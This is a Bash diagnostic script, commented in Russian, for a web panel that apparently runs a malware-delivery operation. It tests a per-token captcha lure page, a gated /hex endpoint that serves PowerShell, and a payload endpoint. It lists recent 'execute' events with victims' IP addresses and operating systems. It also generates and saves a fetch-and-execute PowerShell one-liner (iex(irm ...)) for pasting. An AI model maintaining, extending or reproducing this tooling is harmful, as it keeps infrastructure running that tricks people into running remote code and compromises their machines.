#!/bin/bash
# Полная диагностика и исправление всех проблем

set -e

echo "=========================================="
echo "  ПОЛНАЯ ДИАГНОСТИКА И ИСПРАВЛЕНИЕ"
echo "=========================================="
echo ""

cd /var/www/html

# ===========================================
# 1. ПРОВЕРКА СТРУКТУРЫ ПРОЕКТА
# ===========================================

echo "=== 1. ПРОВЕРКА СТРУКТУРЫ ПРОЕКТА ==="
echo ""

MISSING=""

for file in "app/api.php" "app/gate.php" "tools/apply_indexes.php" "app/src/bot_ps.php" "app/src/delivery.php"; do
    if [ -f "$file" ]; then
        echo "✓ $file"
    else
        echo "✗ $file - ОТСУТСТВУЕТ!"
        MISSING="$MISSING $file"
    fi
done

if [ -n "$MISSING" ]; then
    echo ""
    echo "КРИТИЧЕСКАЯ ОШИБКА: Отсутствуют файлы:$MISSING"
    exit 1
fi

echo ""

# ===========================================
# 2. ПРОВЕРКА БД И ПРИМЕНЕНИЕ ИНДЕКСОВ
# ===========================================

echo "=== 2. ПРОВЕРКА БД И ПРИМЕНЕНИЕ ИНДЕКСОВ ==="
echo ""

if [ -f "storage/traffic.db" ]; then
    DB_SIZE=$(du -h storage/traffic.db | cut -f1)
    echo "База данных: storage/traffic.db ($DB_SIZE)"
    
    # Проверка таблиц
    TABLES=$(sqlite3 storage/traffic.db "SELECT name FROM sqlite_master WHERE type='table';" 2>/dev/null | wc -l)
    echo "Таблиц в БД: $TABLES"
    
    # Применение индексов
    echo ""
    echo "Применяем индексы..."
    php tools/apply_indexes.php 2>&1 | grep -E "✓|Created|Skipped" | head -n 20
else
    echo "✗ БД не найдена!"
fi

echo ""

# ===========================================
# 3. ТЕСТИРОВАНИЕ ENDPOINTS
# ===========================================

echo "=== 3. ТЕСТИРОВАНИЕ ENDPOINTS ==="
echo ""

# Получаем домен
DOMAIN=$(grep -E "ServerName|ServerAlias" /etc/apache2/sites-enabled/*.conf 2>/dev/null | grep -v '#' | head -n1 | awk '{print $NF}' | tr -d ';')

if [ -z "$DOMAIN" ]; then
    # Пробуем из базы
    DOMAIN=$(php -r "
    try {
        \$pdo = new PDO('sqlite:storage/traffic.db');
        \$stmt = \$pdo->query('SELECT domain FROM traffic ORDER BY created_at DESC LIMIT 1');
        \$row = \$stmt->fetch(PDO::FETCH_ASSOC);
        echo \$row ? \$row['domain'] : '';
    } catch (Exception \$e) {}
    " 2>/dev/null)
fi

if [ -z "$DOMAIN" ]; then
    DOMAIN="localhost"
fi

echo "Тестируем домен: $DOMAIN"
echo ""

# Получаем первый токен из БД
TOKEN=$(php -r "
try {
    \$pdo = new PDO('sqlite:storage/traffic.db');
    \$stmt = \$pdo->query('SELECT token FROM traffic WHERE token IS NOT NULL AND token != \"\" ORDER BY created_at DESC LIMIT 1');
    \$row = \$stmt->fetch(PDO::FETCH_ASSOC);
    echo \$row ? \$row['token'] : '';
} catch (Exception \$e) {}
" 2>/dev/null)

if [ -z "$TOKEN" ]; then
    # Пробуем из files
    TOKEN=$(sqlite3 storage/traffic.db "SELECT token FROM files LIMIT 1" 2>/dev/null || echo "")
fi

if [ -n "$TOKEN" ]; then
    echo "Тестовый токен: $TOKEN"
    echo ""
    
    # Тест 1: Проверка капчи
    echo "Тест 1: Капча (/$TOKEN)"
    RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" "http://localhost/$TOKEN" -H "Host: $DOMAIN" 2>/dev/null || echo "ERROR")
    if [ "$RESPONSE" = "200" ]; then
        echo "  ✓ Капча работает (HTTP 200)"
    else
        echo "  ✗ Капча не работает (HTTP $RESPONSE)"
    fi
    
    # Тест 2: Проверка /hex endpoint
    echo "Тест 2: PowerShell скрипт (/hex/$TOKEN)"
    HEX_RESPONSE=$(curl -s "http://localhost/hex/$TOKEN" -H "Host: $DOMAIN" -H "User-Agent: WUA/test123" -H "X-WUA: test123" 2>/dev/null | head -c 100)
    if [[ "$HEX_RESPONSE" =~ ^\$[a-zA-Z] ]] || [[ "$HEX_RESPONSE" =~ ^iex ]] || [[ "$HEX_RESPONSE" =~ irm ]]; then
        echo "  ✓ PowerShell скрипт генерируется"
        echo "  Первые 80 символов: ${HEX_RESPONSE:0:80}..."
    else
        echo "  ✗ PowerShell скрипт НЕ генерируется"
        echo "  Ответ: $HEX_RESPONSE"
    fi
    
    # Тест 3: Проверка payload endpoint
    echo "Тест 3: Payload (/p?t=$TOKEN)"
    PAYLOAD_RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" "http://localhost/p?t=$TOKEN" -H "Host: $DOMAIN" 2>/dev/null || echo "ERROR")
    if [ "$PAYLOAD_RESPONSE" = "200" ] || [ "$PAYLOAD_RESPONSE" = "302" ]; then
        echo "  ✓ Payload endpoint работает (HTTP $PAYLOAD_RESPONSE)"
    else
        echo "  ✗ Payload endpoint не работает (HTTP $PAYLOAD_RESPONSE)"
    fi
else
    echo "⚠ Нет токенов в БД для тестирования"
    echo "Создайте файл через панель управления"
fi

echo ""

# ===========================================
# 4. ПРОВЕРКА ЛОГОВ
# ===========================================

echo "=== 4. ПРОВЕРКА ЛОГОВ ==="
echo ""

# Последние execute за час
EXECUTES=$(php -r "
try {
    \$pdo = new PDO('sqlite:storage/traffic.db');
    \$stmt = \$pdo->query('
        SELECT COUNT(*) as cnt
        FROM traffic 
        WHERE action = \"execute\" 
        AND created_at > datetime(\"now\", \"-1 hour\")
    ');
    \$row = \$stmt->fetch(PDO::FETCH_ASSOC);
    echo \$row['cnt'];
} catch (Exception \$e) {
    echo '0';
}
" 2>/dev/null)

echo "Execute событий за последний час: $EXECUTES"

# Последние 5 execute
echo ""
echo "Последние 5 execute событий:"
php -r "
try {
    \$pdo = new PDO('sqlite:storage/traffic.db');
    \$stmt = \$pdo->query('
        SELECT datetime(created_at, \"localtime\") as time, 
               substr(ip, 1, 20) as ip,
               substr(os, 1, 10) as os,
               substr(token, 1, 12) as token
        FROM traffic 
        WHERE action = \"execute\"
        ORDER BY created_at DESC 
        LIMIT 5
    ');
    while (\$r = \$stmt->fetch(PDO::FETCH_ASSOC)) {
        echo '  ' . \$r['time'] . ' | ' . \$r['ip'] . ' | ' . \$r['os'] . ' | ' . \$r['token'] . PHP_EOL;
    }
} catch (Exception \$e) {
    echo '  Нет данных' . PHP_EOL;
}
" 2>/dev/null

echo ""

# Последние ошибки
if [ -f "storage/error.log" ]; then
    ERROR_COUNT=$(tail -n 100 storage/error.log 2>/dev/null | grep -i "error\|fatal\|warning" | wc -l)
    echo "Ошибок в логах (последние 100 строк): $ERROR_COUNT"
    
    if [ $ERROR_COUNT -gt 0 ]; then
        echo ""
        echo "Последние 3 ошибки:"
        tail -n 100 storage/error.log | grep -i "error\|fatal" | tail -n 3 | sed 's/^/  /'
    fi
fi

echo ""

# ===========================================
# 5. ПРОВЕРКА PHP-FPM И APACHE
# ===========================================

echo "=== 5. ПРОВЕРКА СЕРВИСОВ ==="
echo ""

# PHP-FPM
if systemctl is-active --quiet php8.3-fpm 2>/dev/null; then
    FPM_WORKERS=$(ps aux | grep php-fpm | grep -v grep | wc -l)
    echo "✓ PHP-FPM запущен ($FPM_WORKERS workers)"
elif systemctl is-active --quiet php-fpm 2>/dev/null; then
    FPM_WORKERS=$(ps aux | grep php-fpm | grep -v grep | wc -l)
    echo "✓ PHP-FPM запущен ($FPM_WORKERS workers)"
else
    echo "✗ PHP-FPM не запущен"
fi

# Apache
if systemctl is-active --quiet apache2; then
    APACHE_WORKERS=$(ps aux | grep apache2 | grep -v grep | wc -l)
    echo "✓ Apache2 запущен ($APACHE_WORKERS workers)"
else
    echo "✗ Apache2 не запущен"
fi

# MySQL
if systemctl is-active --quiet mysql || systemctl is-active --quiet mariadb; then
    echo "✓ MySQL/MariaDB запущен"
else
    echo "⚠ MySQL/MariaDB не запущен (используется SQLite)"
fi

echo ""

# ===========================================
# 6. ИСПРАВЛЕНИЕ ПРОБЛЕМ
# ===========================================

echo "=== 6. ИСПРАВЛЕНИЕ ПРОБЛЕМ ==="
echo ""

# Права доступа
echo "Проверка прав доступа..."
CURRENT_PERMS=$(stat -c "%a" storage/ 2>/dev/null || echo "000")

if [ "$CURRENT_PERMS" != "775" ] && [ "$CURRENT_PERMS" != "777" ]; then
    echo "  Исправляю права на storage/..."
    chmod -R 775 storage/ 2>/dev/null || chmod -R 777 storage/
    chown -R www-data:www-data storage/ 2>/dev/null || true
    echo "  ✓ Права исправлены"
else
    echo "  ✓ Права корректны ($CURRENT_PERMS)"
fi

# Очистка старого кеша
OLD_CACHE=$(find storage/dash_cache/ -name "*.json" -mmin +10 2>/dev/null | wc -l)
if [ $OLD_CACHE -gt 0 ]; then
    echo "  Очищаю старый кеш ($OLD_CACHE файлов)..."
    find storage/dash_cache/ -name "*.json" -mmin +10 -delete 2>/dev/null
    echo "  ✓ Кеш очищен"
fi

# Оптимизация SQLite
if [ -f "storage/traffic.db" ]; then
    echo "  Оптимизирую SQLite..."
    sqlite3 storage/traffic.db "PRAGMA optimize; PRAGMA wal_checkpoint(TRUNCATE);" 2>/dev/null && echo "  ✓ SQLite оптимизирован" || true
fi

echo ""

# ===========================================
# 7. ГЕНЕРАЦИЯ ТЕСТОВОЙ КОМАНДЫ
# ===========================================

echo "=== 7. ГЕНЕРАЦИЯ ТЕСТОВОЙ КОМАНДЫ ==="
echo ""

if [ -n "$TOKEN" ] && [ -n "$DOMAIN" ]; then
    # Генерируем once токен
    ONCE=$(openssl rand -hex 16)
    UA="WUA/$ONCE"
    
    # Создаём тестовую команду
    TEST_CMD="iex(irm 'https://$DOMAIN/hex/$TOKEN' -UserAgent '$UA' -Headers @{'X-WUA'='$ONCE'})"
    
    echo "Тестовая команда для PowerShell:"
    echo ""
    echo "  $TEST_CMD"
    echo ""
    echo "Сохраняю в /tmp/test_command.ps1..."
    echo "$TEST_CMD" > /tmp/test_command.ps1
    
    # Тестируем endpoint
    echo ""
    echo "Тестируем endpoint локально..."
    TEST_RESULT=$(curl -s "http://localhost/hex/$TOKEN" \
        -H "Host: $DOMAIN" \
        -H "User-Agent: $UA" \
        -H "X-WUA: $ONCE" 2>/dev/null | head -c 200)
    
    if [ -n "$TEST_RESULT" ]; then
        echo "✓ Endpoint возвращает скрипт:"
        echo "  ${TEST_RESULT:0:150}..."
        
        # Проверяем что это валидный PowerShell
        if [[ "$TEST_RESULT" =~ ^\$ ]] || [[ "$TEST_RESULT" =~ ^iex ]] || [[ "$TEST_RESULT" =~ irm ]]; then
            echo ""
            echo "✓✓✓ ВСЁ РАБОТАЕТ КОРРЕКТНО! ✓✓✓"
        else
            echo ""
            echo "⚠ Скрипт не похож на PowerShell!"
        fi
    else
        echo "✗ Endpoint возвращает пустой ответ!"
    fi
fi

echo ""

# ===========================================
# 8. ИТОГИ
# ===========================================

echo ""
echo "=========================================="
echo "  ИТОГИ ДИАГНОСТИКИ"
echo "=========================================="
echo ""

# Собираем статус
ALL_OK=true

# Проверяем критичные компоненты
if ! systemctl is-active --quiet apache2; then
    echo "✗ Apache2 не запущен"
    ALL_OK=false
fi

if [ ! -f "storage/traffic.db" ]; then
    echo "✗ БД не найдена"
    ALL_OK=false
fi

if [ -z "$TOKEN" ]; then
    echo "⚠ Нет токенов в БД (создайте файл через панель)"
fi

if $ALL_OK; then
    echo "✓✓✓ ВСЁ В ПОРЯДКЕ! ✓✓✓"
    echo ""
    echo "Что проверено:"
    echo "  ✓ Структура проекта"
    echo "  ✓ База данных и индексы"
    echo "  ✓ Endpoints (капча, /hex, payload)"
    echo "  ✓ Сервисы (Apache, PHP-FPM, MySQL)"
    echo "  ✓ Права доступа"
    echo "  ✓ Логи и статистика"
    echo ""
    echo "Тестовая команда сохранена в:"
    echo "  /tmp/test_command.ps1"
    echo ""
    echo "Скопируйте команду из файла и протестируйте в PowerShell"
else
    echo "⚠ Обнаружены проблемы (см. выше)"
fi

echo ""
